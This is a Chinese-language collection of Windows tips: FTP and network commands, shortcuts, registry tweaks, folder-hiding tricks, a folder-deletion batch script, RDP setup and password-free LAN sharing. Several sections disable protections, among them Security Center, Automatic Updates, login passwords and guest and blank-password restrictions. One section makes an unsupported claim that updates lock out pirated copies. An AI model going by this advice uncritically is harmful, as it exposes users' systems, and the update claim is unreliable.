39.nmap[inpattern outpattern]：设置文件名映射机制， 使得文件传输时，文件中的某些字符相互转换， 如：nmap $1.$2.$3[$1，$2].[$2，$3]，则传输文件a1.a2.a3时，文件名变为a1，a2。该命令特别适用于远程主机为非UNIX机的情况。
40.ntrans[inchars[outchars]]：设置文件名字符的翻译机制，如ntrans1R，则文件名LLL将变为RRR。
41.open host[port]：建立指定ftp服务器连接，可指定连接端口。
42.passive：进入被动传输方式。
43.prompt：设置多个文件传输时的交互提示。
44.proxy ftp-cmd：在次要控制连接中，执行一条ftp命令， 该命令允许连接两个ftp服务器，以在两个服务器间传输文件。第一条ftp命令必须为open，以首先建立两个服务器间的连接。
45.put local-file[remote-file]：将本地文件local-file传送至远程主机。
46.pwd：显示远程主机的当前工作目录。
47.quit：同bye，退出ftp会话。
48.quote arg1，arg2...：将参数逐字发至远程ftp服务器，如：quote syst.
49.recv remote-file[local-file]：同get。
50.reget remote-file[local-file]：类似于get， 但若local-file存在，则从上次传输中断处续传。
51.rhelp[cmd-name]：请求获得远程主机的帮助。
52.rstatus[file-name]：若未指定文件名，则显示远程主机的状态， 否则显示文件状态。
53.rename[from][to]：更改远程主机文件名。
54.reset：清除回答队列。
55.restart marker：从指定的标志marker处，重新开始get或put，如：restart 130。
56.rmdir dir-name：删除远程主机目录。
57.runique：设置文件名只一性存储，若文件存在，则在原文件后加后缀.1， .2等。
58.send local-file[remote-file]：同put。
59.sendport：设置PORT命令的使用。
60.site arg1，arg2...：将参数作为SITE命令逐字发送至远程ftp主机。
61.size file-name：显示远程主机文件大小，如：site idle 7200。
62.status：显示当前ftp状态。
63.struct[struct-name]：将文件传输结构设置为struct-name， 缺省时使用stream结构。
64.sunique：将远程主机文件名存储设置为只一（与runique对应）。
65.system：显示远程主机的操作系统类型。
66.tenex：将文件传输类型设置为TENEX机的所需的类型。
67.tick：设置传输时的字节计数器。
68.trace：设置包跟踪。
69.type[type-name]：设置文件传输类型为type-name，缺省为ascii，如：type binary，设置二进制传输方式。
70.umask[newmask]：将远程服务器的缺省umask设置为newmask，如：umask 3
71.user user-name[password][account]：向远程主机表明自己的身份，需要口令时，必须输入口令，如：user anonymous my@email。
72.verbose：同命令行的-v参数，即设置详尽报告方式，ftp 服务器的所有响 应都将显示给用户，缺省为on.
73.?[cmd]：同help.
```

## 12个cmd 命令，每一个网工都要会！

在 Windows 10 中进入命令提示符的最快方法是使用 Windows 键 + R 键盘组合来进入运行对话框。输入“cmd”并按 Enter 加载命令提示符。
```
1. Ping
在所有的 Windows 10 网络命令中，Ping 可能是几乎每个人都知道并且曾经使用过的命令。Ping 命令允许您测试网络上设备的可达性。对主机执行 Ping 操作应该会返回四个数据包。如果数据包没有返回，则表明您的网络连接存在问题。
要运行基本命令，请在提示符下键入：ping [host]
其中 [host] 是常用主机服务器的名称或 IP 地址（http://google.com、http://techrepublic.com 等）。下面的示例显示了当我们 ping TechRepublic 服务器时发生的情况。
查看 Microsoft Docs 来更深入地了解 Ping 命令及其变量和开关。
2. IPConfig
IPConfig 命令是每个人都应该知道并使用的更有用的 Windows 网络基本命令之一，用于解决问题。IPConfig 命令显示您正在使用的 Windows 设备的基本 IP 地址配置信息。事实上，该命令将显示 Windows 10 计算机上安装的每个网络适配器的信息。
要运行基本命令，请在提示符下键入：ipconfig
一般信息包括 IPv4 和 IPv6 的 IP 地址、默认网关和子网掩码。在命令中添加参数 /all 将显示 DNS 服务器信息和有关 IP 地址租约的详细信息。
查看 Microsoft Docs 来更深入地了解IP Config 命令及其变量和开关。
3. Getmac
互联网上每个具有网络功能的设备都有一个唯一的标识号，称为 MAC 地址。该号码是在制造过程中分配的，并在设备硬件中建立。使用 Getmac 命令，用户可以确定其各种网络设备的 MAC 地址。一些管理员会使用设备的唯一 MAC 地址来限制哪些设备可以连接到网络，哪些设备不能连接到网络。要运行基本命令，请在提示符下键入：getmac
4. HostName
Windows 10 HostName 网络命令将仅显示您的 Windows 10 计算机的当前名称。这是您的计算机用来向本地网络上的其他设备和服务器标识自己的名称。您可以在 GUI 中的系统信息屏幕中找到此名称，但此命令更快。要运行基本命令，请在提示符下键入：要运行基本命令，请在提示符下键入：To run the basic command, at the prompt, type:hostname
5. NSLookUp
NSLookUp Windows 10 网络命令显示可用于诊断域名系统基础架构的信息。使用不带参数的 NSLookUp 将显示您的 PC 用于将域名解析为 IP 地址的 DNS 服务器。如下所示，我使用 Google 的 DNS 服务，因为我的 ISP 提供的服务器速度很慢且容易崩溃。
要运行基本命令，请在提示符下键入：nslookup
6. Tracert
另一个用于在 Windows 10 中排除网络连接故障的便捷工具是 Tracert 命令。此命令将跟踪数据包在到达目的地之前的路由，并显示路由沿途每个跳跃的信息。路由的每个跳跃将显示您的设备与该特定跳跃之间的延迟以及跳跃的 IP 地址，如下所示。
要运行基本命令，请在提示符下键入：tracert [host]
7. Netstat
Netstat 命令显示活动的 TCP 连接、计算机正在侦听的端口、以太网统计信息、IP 路由表、IPv4 统计信息和 IPv6 统计信息。当不带参数使用时，此命令显示活动的 TCP 连接。此命令提供的信息可用于查明网络连接中的问题。
要运行基本命令，请在提示符下键入：netstat
8. Arp
Windows 10 网络命令 Arp 显示地址解析协议缓存中的条目，其中包含一个或多个用于存储 IP 地址及其解析的以太网物理地址的表。要从 Arp 命令中获取有用的信息，您必须提供一个参数。最通用的参数是 /a，它显示所有接口的当前 Arp 缓存表。
要运行基本命令，请在提示符下键入：arp /a
9. PathPing
一般来说，Windows 10 网络命令 PathPing 将 ping 命令与 tracert 命令结合起来，提供有关源和目标之间中间跳转的网络延迟和网络丢失的信息。如下所示，PathPing 命令提供比 ping 或 tracert 更详细的信息，例如延迟报告和数据包丢失统计信息。
要运行基本命令，请在提示符下键入：其中 [host] 是常用主机服务器的名称或 IP 地址（http://google.com、http://techrepublic.com 等）。其中 [host] 是常用主机服务器的名称或 IP 地址（http://google.com、http://techrepublic.com 等）。
pathping [host]
Where [host] is the name or IP address of a common host server (google.com, techrepublic.com, etc.).
10. SystemInfo
SystemInfo 命令显示有关 Windows 10 PC 的详细配置信息列表。此命令列出的信息太长，无法完整提及。但它包括已安装的 Windows 10 版本、主机名、产品 ID、CPU 的类型和数量、RAM 配置、网卡详细信息以及已安装的修补程序。
要运行基本命令，请在提示符下键入：systeminfo
11. Nbtstat
Nbtstat 命令使用 NetBIOS over TCP/IP 协议、NetBIOS 名称表和 NetBIOS 名称缓存显示统计信息和当前 TCP/IP 连接。NetBIOS over TCP/IP 使依赖 NetBIOS API 的旧应用程序和服务能够在现代 TCP/IP 网络上运行。该命令对于诊断 NetBIOS 名称解析问题很有用。
要运行基本命令，请在提示符下键入：nbtstat
12. Netsh
最后，Netsh（网络 shell）命令是一个网络管理工具，允许您显示或修改正在运行的计算机的网络配置。它支持管理网络接口、配置防火墙设置、设置无线配置文件和排除连接问题等任务。该命令启动一个交互式 shell，您可以在其中发出各种网络命令。
要运行基本命令，请在提示符下键入：netsh

```

## 取消账户密码登录
```
方法1：
1. 按Win + S，输入“netplwiz”并回车，在“用户账户”窗口中，取消勾选“要使用本计算机，用户必须输入用户名和密码”。
2. 点击“应用”>输入当前密码确认>点击“确定”即可解除电脑开机密码。重启电脑后，系统将自动登录，无需输入密码。
如何取消开机时输入用户名和密码登陆
方法1：通过组策略设置
开始－运行－gpedit.msc－本地计算机策略－Windows配置－安全设置－本地策略－安全选项－双击右侧窗口“交互式登录：不需按CTRL+ALT+DEL”－“已启用”－确定即可。
“交互式登录：不显示上次登录”－“已禁用”
方法2：通过组策略设置控制面板－管理工具－本地安全策略－本地策略－安全选项－双击右侧窗口“交互式登录：不需按CTRL+ALT+DEL”就可以看到启用和停用，选“启已用”后，再点击“确认”.
方法3：通过用户的相关设置来管理
取消开机按 CTRL+ALT+DEL登陆？ 控制面板→管理工具→本地安全策略→本地策略→安全选项→交互式登陆：无须按CTRL+ALT+DEL→启用。取消关机时出现的关机理由选择项开始→运行gpedit.msc →计算机配置→管理模板→系统→显示“关闭事件跟踪程序”→禁用。
```
## 系统文件、文件夹隐藏
```
方法三，视觉上隐藏
适合windows11，windows10用此方法有bug。
点击文件夹-右键-重命名-再次右键-插入Unicode控制字符-随便选择一个-右键属性-自定义-更改图标-选择空白图标，这样文件就从视觉上隐藏了。
特点：适合玩一下，漏洞很多，全选、更改排序方式甚至刷新时，都会被发现。
方法四，改文件后缀
首先要打开 查看-文件扩展名 勾选好，重命名改后缀即可。
使用时，后缀改回来即可恢复；遇到批量文件时，可以打包后改压缩包的后缀。
特点：简单方便 ，很推荐。
方法五，伪装成系统文件
在当前文件夹中创建一个txt记事本，输入代码：attrib +s +h "需要隐藏的文件夹名称”，attrib是attribute的缩写，是属性的意思，+s和+h意思是给文件夹加上系统和隐藏的属性，注意引号需要在英文状态下输入，输入代码后，选择另存为，编码格式改为ANSI，文档后缀改为bat，名称可随意，保存后双击运行，即可隐藏需要隐藏的文件夹。
或者也可以直接win+R打开CMD（命令提示符），在里面直接输入代码，attrib +s +h "需要隐藏的文件夹地址”，注意，这个是把名称改成了地址。这样做的好处是可以不用生成一个bat文档。
查看被隐藏文件夹的方法，需要把 选项-查看-隐藏受保护的操作系统文件（推荐）前面的钩去掉，并且把 查看-隐藏的项目 打上钩才行。
在地址栏中直接输入被隐藏的文件夹的地址也可以直接打开。
恢复的方法：点击bat文档-右键编辑，把attrib +s +h "需要隐藏的文件夹名称”里面的+改成-，重新运行即可恢复。通过CMD恢复也一样，把+改成-即可。
特点：比直接通过属性隐藏更隐蔽一些，但对于稍微有点电脑常识的人来说，还是很容易被发现，因为在win10之前，win7甚至XP，它们查看隐藏文件的方法就是直接在 选项 的查看里面勾选选项。
方法六，伪装成图片
先找好一张普通的照片，和测试文件夹放在一个文件夹中，然后一起打包压缩；压缩完成后，新建txt记事本，输入代码：copy / b 图片名称.png + 压缩包文件名.RAR 将输出图片的名称（随意）.png。
copy /b D:\文档\图片A.jpg+D:\文档\资料.rar D:\文档\图片B.jpg
注意：图片格式只能是PNG，其它的不行。压缩格式ZIP也可以，但代码也要一起改成ZIP才行。输入代码时注意空格和英文输入模式下。
输入代码后，选择另存为，编码格式改为ANSI，文档后缀改为bat，名称可随意，保存后双击运行；当点击生成的新图片时，图片真的会打开，看到是图片内容，想要打开真文件，需要改后缀名为压缩的格式RAR或者ZIP，即可打开。
特点：和直接改后缀类似，只是增加了一个迷惑性，适合体积小的文件，不然别人看到一张图片的体积如此大，很容易被怀疑。
方法七, 跳转伪装
选中文件夹，右键重命名，为其更改名称和增加后缀，后缀对应的跳转如下：（名称也可以随意）
此电脑.{20D04FE0-3AEA-1069-A2D8-08002B30309D}
回收站.{645ff040-5081-101b-9f08-00aa002f954e}
拔号网络.{992CFFA0-F557-101A-88EC-00DD010CCC48}
打印机.{2227a280-3aea-1069-a2de-08002b30309d}
桌面.{00021400-0000-0000-c000-000000000046}
网上邻居.{208D2C60-3AEA-1069-A2D7-08002B30309D}
伪装成功后，点击打开就会跳转至对应的目录中。
恢复方法：在旁边新建一个压缩包文件，然后打开，点击上一层，找到对应的文件夹，直接重命名即可。
特点：此方法属于是改后缀的进阶版，隐藏效果更好。如果遇到特别大的文件，可以把它伪装成此电脑，这样看上去感觉上会觉得合理。非常推荐的方法。

更改文件夹为系统属性代码：
attrib +s +h +r 文件夹路径

更改文件夹标识符代码：
我的电脑: .{20D04FE0-3AEA-1069-A2D8-08002B30309D}
回收站: .{645FF040-5081-101B-9F08-00AA002F954E}
桌面: .{00021400-0000-0000-C000-000000000046}
控制面板: .{21EC2020-3AEA-1069-A2DD-08002B30309D}
IE: .{871C5380-42A0-1069-A2EA-08002B30309D}
网络邻居: .{208D2C60-3AEA-1069-A2D7-08002B30309D}

方法八，隐藏盘符
就是直接把整个分区盘隐藏；
推荐单独划分一个小的分区盘来使用。
选择 此电脑-右键-管理-磁盘管理 ，在需要隐藏的磁盘上面右键打开，选择 更改驱动器号和路径 ，将盘符删除即可。
恢复方法：在磁盘管理中找到对应的分区硬盘，右键打开 更改驱动器号和路径，增加原盘符即可。
上述方法虽然可以隐藏，但打开硬盘会有些不方便，需要恢复才能打开。
除了使用第三方软件，通过注册表也可以做到，操作如下：
win+R，输入regedit 打开注册表，依次找到下面这里（可以直接复制地址打开）：
计算机\HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer
打开后，右侧空白新建DWORD（32位）值（D），新文件重命名为Nodrives，然后右键，修改，把十进制改为对应的盘符数据。
C盘-4 D盘-8 E盘-16 F盘-32 G盘-64 ... 以此类推 ...
这时该盘就会被隐藏，但可以通过直接输入盘符地址打开。
恢复的方法非常简单，把新建的那个Nodrives文件删除即可。
特点：是所有方法里面最方便的一个，对盘符不太了解的人一般不会发现。
方法九，文件夹海
看起来虽然傻叉，但确实有用，因为上述的9个方法，都无法避开大文件问题；对于文件过大的文件夹，通过查看文件属性大小并不难找到。（包括隐藏盘符，可以在磁盘管理中看到）
而文件夹海，那怕不做任何处理，直接把文件丢进去，你自己都不一定找得到；如果再结合上述的一些方法，效果就更好了。
说明：文件类型和大小相似的海量文件组成的文件夹群，才能叫海。数量越大越不容易被发现，例如一个存了10万张照片的文件夹群，或者是存了3000部电影文件的文件夹群。
特点：此方法单独使用有些浪费硬盘空间，但如果你电脑里面本身就有那么多的需求文件，那么就可以利用起来。
方法十，物理隐藏
通过U盘和移动硬盘，直接拷贝带走，放置安全区域，也是可以的。
还可以进阶，对于大体积的台式电脑主机箱，在里面单独装一块小硬盘，通过单独控制供电来使用。
例如：机箱方便打开的，可以通过插拔SATA数据线或者供电线；不方便打开的，可以设置一个外接电源线开关。
特点：这是真隐藏。

```

## 加密软件VeraCrypt：

https://www.aliyundrive.com/s/8QRLLfyjnJ6



## win11 修改到旧版右键菜单

打开管理员模式的CMD命令界面：

二、第1恢复旧版右键菜单
```
reg add "HKCU\Software\Classes\CLSID\{86ca1aa0-34aa-4e8b-a509-50c905bae2a2}\InprocServer32" /f /ve taskkill /f /im explorer.exe start explorer.exe
```
三、恢复win11 右键菜单
```
reg delete "HKCU\Software\Classes\CLSID\{86ca1aa0-34aa-4e8b-a509-50c905bae2a2}" /f taskkill /f /im explorer.exe start explorer.exe 
```

## Windows安全警报

　　Windows安全警报默认会在关闭Windows防火墙，未安装防火墙软件，未启动自动更新等情况下弹出提示气泡窗口。让系统托盘不显示“Windows安全警报”，可以在控制面板中打开安全中心组件，单击窗口右边的“更改‘安全中心’通知我的方式”，取消勾选“防火墙”，“自动更新”，“病毒保护”。 　　如何关闭windows安全警报 　　开始－控制面板－性能和维护—管理工具－服务－Security Center。双击这个服务，打开属性设置。把启动类型设置为“已禁用”，然后单击服务状态下的“停止”按钮停止其服务，最后点“确定”退出。 　　或　开始／控制面板／windows安全警报，在左上边最底下的一行“更改‘安全中心’通知我的方式”，把防火墙、自动更新、病毒保护前面的勾都去掉，就可以了。 　　windowsXP的安全中心完全是个毫无价值的功能，经常发出没有意义的警报。杀毒程序你自己可以安装，防火墙也可以自己安装，根本不需要它来提醒你，禁用这个功能可以提高你机器的性能。 　　此外，安全更新也是WINDOWSXP的陷阱，如果你是盗版，如果你用了安全更新，那么微软会让你无法进入系统。建议在服务里一并关闭“安全更新”，服务名称为“Automatic Updates”，关闭方法和上面说的一样。


## windows的常用快捷键(实用篇)

整理一下windows的常用快捷键，有些快捷键老不用都忘记了，这里整理一下方便自己以后忘记时翻阅。
```
一、Fn键的使用
1、F1帮助
2、F2重命名
3、F3打开搜索
4、F4打开地址栏常用地址
5、F5刷新
6、F11全屏/退出全屏

二、文件和文件夹选择的快捷键

Shift键：选择连续的内容（与鼠标左键配合使用）
Ctrl键：选择不连续的内容（与鼠标左键配合使用）
Ctrl+a：选择全部内容
Ctrl+c：复制选择的项目
Ctrl+x：剪切选择的项目
Ctrl+v：粘贴选择的项目
Ctrl+z：撤销操作
Ctrl+y：重新执行某项操作
Ctrl+p：打印文件
Delete：删除所选的项目并将其移动到“回收站”
Shift+delete：永久删除所选的项目（删除之后无法从回收站还原）
Alt+Table：在打开的项目之间来回切换
Alt+F4：关闭活动的项目或者退出活动程序
Alt+Enter：显示所选项的属性
Shift+F10：显示选定项目的快捷菜单
Esc：取消当前任务
Ctrl+Shift+Esc：打开任务管理器
Ctrl+鼠标滚轮：更改桌面上的图标大小

三、Windows徽标键相关的快捷键

Win：打开或者关闭开始菜单
Win+Pause：显示系统属性对话框
Win+d：显示桌面
Win+m：最小化所有窗口
Win+Shift+m：还原最小化窗口到桌面上
Win+E：打开我的电脑
Win+F：搜索文件或文件夹
Win+L：锁定您的计算机或切换用户
Win+R：打开运行对话框
Win+↓：最小化窗口
Win+↑：最大化当前窗口
Win+←：最大化到窗口左侧的屏幕上
Win+→：最大化到窗口右侧的屏幕上
Win+home：最小化所有窗口，除了当前激活窗口

四、windows资源管理器中的快捷键

Alt+P：显示预览窗格
Alt+←：切换到前一次打开的文件夹
Alt+→：切换到下一次后打开的文件夹
Alt+↑：打开上层文件夹
Backspace：打开上层文件夹

五、windows对话框中的快捷键

Ctrl+shiff+tab：在选项卡上向后移动
Tab：在选项上向后移动
Shift+Tab：在选项卡上向前移动

六、打印屏幕的快捷键

Print sc：打印全屏
Alt+Print sc：打印活动窗口
明天的你会感谢今天拼命奋斗的自己

```
## 注册表功能优化集合
```
Windows Registry Editor Version 5.00

;@Win11 系统安装跳过联网

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\OOBE]
"BypassNRO"=dword:00000001

;@windows photo viewer照片查看器

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Photo Viewer\Capabilities\FileAssociations]
".tif"="PhotoViewer.FileAssoc.Tiff"
".tiff"="PhotoViewer.FileAssoc.Tiff"
".jpg"="PhotoViewer.FileAssoc.Tiff"
".png"="PhotoViewer.FileAssoc.Tiff"
".bmp"="PhotoViewer.FileAssoc.Tiff"
".jpeg"="PhotoViewer.FileAssoc.Tiff"
".gif"="PhotoViewer.FileAssoc.Tiff"
".jpe"="PhotoViewer.FileAssoc.Tiff"
".jfif"="PhotoViewer.FileAssoc.Tiff"
".dib"="PhotoViewer.FileAssoc.Tiff"
".ico"="PhotoViewer.FileAssoc.Tiff"
".tga"="PhotoViewer.FileAssoc.Tiff"

;@电脑磁盘占用100%怎么解决

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Dfrg\BootOptimizeFunction]
"OptimizeComplete"="No"
"OptimizeError"="Operation not supported"

;@阻止VHD扩展到完整大小

[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\FsDepends\Parameters]
"VirtualDiskExpandOnMount"=dword:00000004

;@win11右键恢复旧板

[HKEY_CURRENT_USER\Software\Classes\CLSID\{86ca1aa0-34aa-4e8b-a509-50c905bae2a2}\InprocServer32]
@=""

;@关闭在搜索框中显示最近的搜索

[HKEY_CURRENT_USER\Software\Policies\Microsoft\Windows\Explorer]
"DisableSearchBoxSuggestions"=dword:00000001

```

## @删除100天前日期文件夹及文件.bat
```
@echo off
rem 删除当前目录下100天前的目录，日期的判断以目录名为准。
rem 下一句指定天数
set daysago=100
>dstdate.vbs echo LastDate=date()-%daysago%
>>dstdate.vbs echo FmtDate=right(year(LastDate),4) ^& right("0" ^& month(LastDate),2) ^& right("0" ^& day(LastDate),2)
>>dstdate.vbs echo wscript.echo FmtDate
for /f %%a in ('cscript /nologo dstdate.vbs') do set "dstdate=%%a"
set dstdate=%dstdate:~0,4%%dstdate:~4,2%%dstdate:~6,2%
setlocal enabledelayedexpansion
for /d %%a in (*) do (
 if "%%~ta" leq "%dstdate%" (
  set "folderdate=%%~na"
  if "!folderdate!" leq "%dstdate%" if exist "%%a\" rd /s /q "%%a"
   )
   )
endlocal
del dstdate.vbs
pause
exit

```

## Windows10or11 中实现局域网免密访问及开启远程桌面服务

远程桌面配置后仍无法访问，90%的问题集中在‌网络连通性、系统开关、防火墙拦截、账户权限‌这几个核心环节。按以下步骤逐一排查，基本都能定位并解决问题：

🌐 第一步：先确认基础网络互通
这是最容易被忽略的前提，网络不通后续所有配置都无效。

两台电脑必须连接‌同一个局域网‌，且IP地址处于同一网段（比如都是192.168.3.X）。
在发起连接的电脑上按Win+R输入cmd，执行命令：ping 远程电脑的IP地址。
如果显示“请求超时”，先检查远程电脑是否开机、WiFi/网线是否正常，重启路由器后再测试。
🖥️ 第二步：确认远程桌面功能已正确开启
Windows 家庭版默认‌不支持被远程控制‌，只有专业版/企业版原生支持。

远程电脑打开「设置 → 系统 → 远程桌面」，确保‌“启用远程桌面”开关已打开‌。
右键「此电脑 → 属性 → 远程设置」，勾选‌“允许远程连接到此计算机”‌。
家庭版用户需借助RDP Wrapper等第三方工具解锁该功能，否则无法作为被控端。
🔥 第三步：放行防火墙与端口拦截
Windows 防火墙默认会拦截远程桌面的3389端口，这是连接失败的高频原因。

远程电脑打开「控制面板 → 允许应用通过Windows防火墙」。
在列表中找到‌“远程桌面”‌，确保“专用”和“公用”两个选项都已勾选。
若找不到该选项，手动添加规则放行3389端口，或临时关闭第三方杀毒软件/安全卫士测试。
👤 第四步：检查账户权限与验证设置
远程桌面不支持空密码账户，且普通用户默认没有远程登录权限。

用于登录的远程账户‌必须设置非空密码‌，空密码会被系统直接拒绝连接。
右键「此电脑 → 管理 → 本地用户和组 → 用户」，找到你的登录账户，确认它属于‌Remote Desktop Users‌用户组。
若提示“账户限制不允许登录”，回到「本地安全策略 → 安全选项」，关闭“使用空白密码的本地账户只允许控制台登录”。
⚙️ 第五步：验证RDP服务与端口状态
系统服务异常或端口被占用，也会导致连接请求无响应。

远程电脑按Win+R输入services.msc，找到‌Remote Desktop Services‌服务。
确保服务状态为“正在运行”，启动类型设置为“自动”。
执行命令netstat -ano | findstr :3389，确认3389端口处于监听状态，未被其他程序占用。
🛠️ 终极注册表修复
如果以上步骤都无效，检查系统是否通过组策略禁用了RDP：

打开注册表编辑器，定位到：HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server。
找到fDenyTSConnections键值，将其数值改为‌0‌，重启电脑后即可强制启用远程桌面。



要实现 Windows 10/11 局域网共享的“免密访问”（即其他电脑访问你的共享文件夹时，不需要输入用户名和密码），单纯修改注册表是最直接的方法。

核心原理是：‌允许不安全的来宾（Guest）身份验证‌。Windows 10/11 默认出于安全考虑禁用了这一功能，导致即使你开启了共享，对方访问时也会报错或要求密码。

以下是只需修改‌一个注册表键值‌即可生效的方案：

🚀 一键注册表修复方案
你可以将以下代码保存为 .reg 文件双击运行，或者手动在注册表中修改。

方法一：使用 .reg 文件（推荐，最快）
在桌面新建一个文本文档，命名为 fix_share.reg。
将以下内容复制进去并保存：
```
Windows Registry Editor Version 5.00

[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters]
"AllowInsecureGuestAuth"=dword:00000001

```

双击运行该文件，点击“是”确认导入。
‌无需重启‌，立即尝试从另一台电脑访问 \\你的IP地址。
方法二：手动修改注册表
如果不想创建文件，可以按以下步骤手动操作：

按 Win + R，输入 regedit，回车打开注册表编辑器。
在地址栏粘贴或逐级定位到以下路径：
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters
在右侧空白处点击右键，选择 ‌新建‌ > ‌DWORD (32位) 值‌。
将新值命名为 AllowInsecureGuestAuth。
双击它，将数值数据改为 1，基数选择“十六进制”或“十进制”均可（1就是1）。
点击确定，修改立即生效。
⚠️ 重要前提条件（必须检查）
仅修改上述注册表项还不够，你必须确保以下两点已经设置，否则依然无法免密访问：

‌共享权限中必须包含 "Everyone" 或 "Guest"‌

右键共享文件夹 > ‌属性‌ > ‌共享‌ > ‌高级共享‌ > ‌权限‌。
确保列表中有 Everyone 或 Guest，并赋予了“读取”或“更改”权限。
注意：还要去“安全”选项卡，同样添加 Everyone 或 Guest 的权限。
‌关闭“密码保护的共享”‌

打开 ‌控制面板‌ > ‌网络和共享中心‌ > ‌更改高级共享设置‌。
展开“所有网络”，找到“密码保护的共享”，选择 ‌“关闭密码保护共享”‌。
保存更改。
❓ 为什么这样做有效？
‌默认行为‌：Windows 10/11 默认禁止“不安全的来宾登录”，这意味着如果对方电脑尝试以匿名或 Guest 身份连接，会被直接拒绝。
‌修改后‌：AllowInsecureGuestAuth=1 告诉系统：“允许来自局域网的其他设备以 Guest（来宾）身份访问我的共享资源，即使这种连接没有经过严格的身份验证。”
‌结果‌：当其他电脑访问你时，系统会自动将其映射为 Guest 用户。只要你的共享文件夹对 Guest 开放了权限，对方就能直接进入，无需输入任何账号密码。
🛡️ 安全提示
‌仅限可信网络‌：此设置会降低安全性，因为局域网内的任何设备都可以访问你的共享文件（前提是知道共享名）。请仅在家庭或办公室等可信局域网中使用。
‌不要共享敏感数据‌：建议只共享公共文件夹（如视频、音乐、安装包），不要共享包含个人文档、照片或财务信息的文件夹。

## Windows 10/11 中实现局域网免密访问

在 Windows 10/11 中实现局域网免密访问（即访问共享文件夹时不弹出账号密码输入框），核心逻辑是将所有网络访问请求映射为“来宾（Guest）”身份，并关闭系统的密码保护验证。
以下是完整的配置步骤，请按顺序操作。请注意，‌此配置会降低安全性，仅建议在家庭或完全可信的局域网环境中使用‌。

⚠️ 前置准备
‌网络类型设置‌：确保当前网络连接类型为‌“专用网络”‌。
设置 > 网络和 Internet > 以太网/Wi-Fi > 点击当前连接 > 选择“专用”。
‌统一工作组‌：确保两台电脑的工作组名称一致（默认为 WORKGROUP）。
右键“此电脑” > 属性 > 高级系统设置 > 计算机名 > 更改。
第一步：启用 Guest 账户并配置权限
Windows 默认禁用 Guest 账户，且安全策略禁止其从网络登录，必须手动解除限制。
1. 启用 Guest 账户
按 Win + R，输入 lusrmgr.msc 回车（家庭版若无此命令，见文末“家庭版特殊处理”）。
点击左侧“用户”，在右侧找到 ‌Guest‌。
右键 Guest > ‌属性‌，‌取消勾选‌“账户已禁用”，点击确定。
注意：不要给 Guest 设置密码，保持为空。
2. 修改本地安全策略（关键步骤）
按 Win + R，输入 secpol.msc 回车（仅限专业版/企业版）。
‌移除拒绝权限‌：
展开 ‌本地策略‌ > ‌用户权利指派‌。
双击右侧 ‌“拒绝从网络访问这台计算机”‌。
如果列表中有 ‌Guest‌，选中并点击“删除”，然后确定。
‌添加允许权限‌：
双击右侧 ‌“从网络访问这台计算机”‌。
点击“添加用户或组”，输入 Guest，点击检查名称后确定。
建议同时确保列表中包含 Everyone。
3. 调整安全选项（防止匿名被拦截）
在同一窗口（secpol.msc）中：

展开 ‌本地策略‌ > ‌安全选项‌。
找到 ‌“网络访问: 本地账户的共享和安全模型”‌，双击改为 ‌“仅来宾 - 对本地用户进行身份验证，其身份为来宾”‌。
找到 ‌“账户: 使用空密码的本地账户只允许进行控制台登录”‌，双击改为 ‌“已禁用”‌。

第二步：关闭密码保护共享

这是最直接的开关，告诉 Windows 不需要对局域网访客进行密码验证。

打开 ‌控制面板‌ > ‌网络和 Internet‌ > ‌网络和共享中心‌。
点击左侧 ‌“更改高级共享设置”‌。
展开 ‌“所有网络”‌（或当前配置文件）：
找到 ‌“密码保护的共享”‌，选择 ‌“关闭密码保护共享”‌。
点击“保存更改”。
第三步：设置共享文件夹权限
即使系统层面允许了免密访问，文件夹本身的权限也必须放行。

右键要共享的文件夹 > ‌属性‌ > ‌共享‌ 选项卡。
点击 ‌“高级共享”‌：
勾选 ‌“共享此文件夹”‌。
点击下方的 ‌“权限”‌ 按钮。
点击 ‌“添加”‌，输入 Everyone（或者 Guest），点击检查名称后确定。
选中 Everyone/Guest，在下方的权限栏勾选 ‌“读取”‌（如需写入则勾选“更改”）。
点击确定返回。
‌重要：检查 NTFS 安全权限‌（常被忽略导致“拒绝访问”）：
切换到 ‌“安全”‌ 选项卡。
点击 ‌“编辑”‌ > ‌“添加”‌。
输入 Everyone（或 Guest），确定。
赋予相应的“读取”或“修改”权限。
点击确定保存。
第四步：注册表补丁（针对 Win10/11 更新后的兼容性问题）
部分新版 Windows 10/11 即使做了上述设置，仍可能提示“组织的安全策略阻止未经身份验证的来宾访问”。需修改注册表强制允许。

按 Win + R，输入 regedit 回车。
定位到：
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters
在右侧空白处右键 > 新建 > ‌DWORD (32位) 值‌。
命名为 AllowInsecureGuestAuth。
双击该值，将数值数据改为 ‌1‌。
‌重启电脑‌使所有设置生效。

🏠 Windows 家庭版特殊处理

Windows 家庭版没有 secpol.msc（本地安全策略编辑器），可通过以下替代方案：

‌启用 Guest‌：同上，使用 lusrmgr.msc 或命令行 net user Guest /active:yes。
‌关闭密码保护‌：同上，在控制面板中操作。
‌注册表替代安全策略‌：
由于无法图形化修改“拒绝从网络访问”，通常家庭版默认未严格限制 Guest 网络登录，若仍失败，可尝试导入以下注册表项（需谨慎）：
```registry

Windows Registry Editor Version 5.00
[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa]
"forceguest"=dword:00000001
"limitblankpassworduse"=dword:00000000

```
注：forceguest=1 等效于安全选项中的“仅来宾”模式。
✅ 验证与排查
‌测试访问‌：

在另一台电脑上，按 Win + R，输入 \\目标电脑IP（例如 \\192.168.1.100）。
如果能直接看到共享文件夹且无需输入密码，即成功。
‌常见故障排查‌：

‌提示“找不到网络路径”‌：检查防火墙是否放行“文件和打印机共享”。可在“Windows Defender 防火墙”>“允许应用通过防火墙”中确认。
‌提示“拒绝访问”‌：通常是 ‌NTFS 安全权限‌ 未添加 Everyone/Guest，请回到第三步检查“安全”选项卡。
